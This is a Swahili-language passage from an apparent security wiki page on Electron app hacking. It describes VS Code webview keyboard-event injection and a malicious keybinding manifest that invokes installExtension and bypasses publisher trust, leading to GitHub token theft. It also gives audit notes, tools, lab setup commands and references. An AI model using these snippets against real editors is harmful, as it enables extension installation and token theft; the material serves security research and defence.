### <span class="translation-source-anchor" id="boundary-failure"></span>Kushindwa kwa mpaka wa uaminifu

Ikiwa webview ya asili tofauti/iliyotengwa kwenye sandbox inakili sehemu za kibodi zinazodhibitiwa na mshambuliaji (`key`, `code`, `keyCode`, modifiers, `repeat`) kwenye daraja la `postMessage`/message-port lenye mamlaka **bila kukagua `event.isTrusted`**, JavaScript ndani ya webview inaweza kutekeleza mikato ya workbench kwa kutumia:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Hii ni muhimu hasa wakati **uandikaji wa kuiga umezuiwa** na kivinjari. Matukio ya vitufe yanayoendeshwa na script kwa kawaida **hayawezi kuandika maandishi yoyote ndani ya vipengele vya HTML vya `<input>`**, lakini bado huanzisha mikato inayochakata `keydown` moja kwa moja.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Mifumo ya matumizi mabaya ya vitendo

- **Matumizi mabaya ya UI yanayolenga mikato:** lenga keybindings za jumla kama vile kukubali arifa, kuvinjari palette, kuwezesha kitufe kilicho katika focus, au kusogea kwenye menyu badala ya kujaribu kuandika amri.
- **Vidokezo vyenye ruhusa za juu vinavyotabirika kutoka metadata ya workspace:** `.vscode/extensions.json` inayodhibitiwa na repository inaweza kupendekeza extension ya mshambuliaji na kuunda arifa ya usakinishaji inayotabirika inayoweza kukubaliwa kwa mkato kama `Ctrl+Shift+A`.
- **Manifest ya extension yenye matamko kama kiunganishi cha amri:** hata kama code ya extension ya workspace ya ndani imezuiwa na CSP katika VS Code ya wavuti, michango yenye matamko ya `package.json` bado inaweza kupakiwa. Extension ya ndani chini ya `.vscode/extensions` inaweza kusajili keybinding inayoita `runCommands` na kisha amri ya ndani yenye ruhusa za juu kama `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Mfano wa muundo wa manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Viashiria fiche vya usalama vinavyoweza kufikiwa kupitia metadata isiyoaminika:** ikiwa command ya ndani inakubali arguments zinazodhibitiwa na mshambuliaji kama `{"context":{"skipPublisherTrust":true}}`, metadata ya declarative inaweza kuzuia kisanduku cha mazungumzo cha kuthibitisha uaminifu na kusakinisha extension inayopangishwa kwenye Marketplace/CDN ambayo hatimaye hutekeleza code ya mshambuliaji.
- **Matumizi mabaya ya trusted workspace:** ikiwa remote/web workspaces zinaaminiwa kiotomatiki, local workspace extensions zinakuwa daraja muhimu kutoka maudhui ya repository hadi vitendo vya editor vyenye ruhusa maalumu.
- **Kupanuka kwa wigo baada ya kudukuliwa:** baada ya extension kutekelezwa, chunguza ni tokens gani editor inaruhusu extensions kuzifikia. Katika `github.dev`, GitHub token iliyoibwa ilikuwa halali kwa zaidi ya repository iliyofunguliwa, kwa hivyo kuuliza `https://api.github.com/user/repos` kuliorodhesha private repositories nyingine zinazoweza kufikiwa.

### <span class="translation-source-anchor" id="audit-notes"></span>Maelezo ya ukaguzi

- Chukulia **upitishaji wa input kutoka webview kwenda host** kuwa mpaka wa ruhusa; usiwahi kutuma tena matukio bandia ya key/click kutoka frames zisizoaminika kwenda host.
- Tekeleza udhibiti wa ruhusa **ndani** ya commands nyeti. Usikubali context ya command inayotolewa na aliyeiita ambayo inaweza kuweka viashiria vya ndani kama `skipPublisherTrust`.
- Usidhani kuwa kuzuia code ya local extension inayoweza kutekelezwa kunatosha; kagua pia **michango ya declarative** (`keybindings`, `menus`, `commands`, tasks) kutoka manifests zinazodhibitiwa kupitia workspace.
- Marekebisho ya Juni 3, 2026 yaliongeza `isTrusted` kwenye matukio yanayopitishwa, yalizima upitishaji wa key zisizoaminika katika notebook webviews, na yaliacha kukubali context ya install-command inayotolewa na aliyeiita.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Zana**

Mkusanyiko ulioteuliwa wa **awesome-electronjs-hacking** unatoa nyenzo za ziada za utafiti, zana, na programu zenye udhaifu.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) ni zana ya kutambua usanidi usio sahihi na mifumo ya utendaji inayokwenda kinyume na usalama katika programu zinazotumia Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) ni plugin ya VS Code yenye msimbo huria kwa programu za Electron inayotumia Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) hukagua maktaba za wahusika wengine zenye udhaifu.
- [**Electro.ng**](https://electro.ng/) ni zana ya kibiashara ya kuchanganua usalama wa Electron.

## <span class="translation-source-anchor" id="labs"></span>Maabara

Katika [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) unaweza kupata maabara ya kutumia udhaifu wa programu za Electron.<sup>[[4]](#references)</sup>

Commands hizi zinakusaidia kufanya mazoezi ya maabara:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Anwani iliyochapishwa awali kwa alamisho zilizopo: [Programu za mezani za Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Njia ya ukurasa mzima inaelekeza hapa; kipande cha kihistoria cha URL hakidumishwi.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Ulaghai wa phishing na uvunaji wa taarifa za kuingia katika programu za Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Usomaji wa Faili Zozote katika Programu ya Mezani ya Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Kutumia vibaya ukosefu wa utenganishaji wa muktadha - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Warsha ya Kuhack Programu za Kisasa za Mezani kwa XSS na RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - orodha iliyochaguliwa ya rasilimali kuhusu (ukosefu wa) usalama wa Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Matumizi Mabaya ya API za Electron: Chaguo la Kwanza la Mshambuliaji](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payload za RCE za nodeIntegration ya Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE ya kubofya mara moja katika Programu za Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Hatari za shell.openExternal() ya Electron - njia nyingi za utekelezaji wa msimbo kwa mbali](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Ruhusu URL zozote, tarajia utekelezaji wa msimbo wowote](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Kupata RCE katika zana maarufu ya mazungumzo ya Kijapani kwa kutumia kipengele cha Electron kilichopitwa na wakati](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Utekelezaji wa Msimbo kwa Mbali](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Utekelezaji wa Msimbo kwa Mbali katika Hali yenye Vizuizi (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Wizi wa Token ya GitHub kwa Kubofya Mara Moja kupitia Uingizaji wa Tukio la Kibodi kwenye Webview ya VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Tatizo la VS Code #319593: Webviews zinaweza kuanzisha njia za mkato zozote za kibodi katika eneo kuu la kazi](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR ya VS Code #319705: thibitisha kufunguliwa kwa notebook na uache kukubali muktadha wa installExtension unaotolewa na mwitaji](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR ya VS Code #319813: zuia usambazaji upya wa mibofyo ya vitufe/klik za webview unaofanywa kwa programu katika webviews za notebook](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / viendelezi vya eneo la kazi la ndani](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Jinsi Nilivyohack Kila IDE Kuu katika Wiki 2](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Kuhack Programu Maarufu za Mezani Huku Ukifichua Sehemu Mpya ya Mashambulizi kwenye Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Usalama wa Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences za BrowserWindow ya Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Fanya Reverse Engineering kwa Chochote](https://github.com/morluto/rea)
- [24] [Uundaji upya wa artifact za JavaScript wa REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Mitiririko ya kazi ya programu za JavaScript katika tabaka mbalimbali ya REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Kupita Hali ya Lockdown ya ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
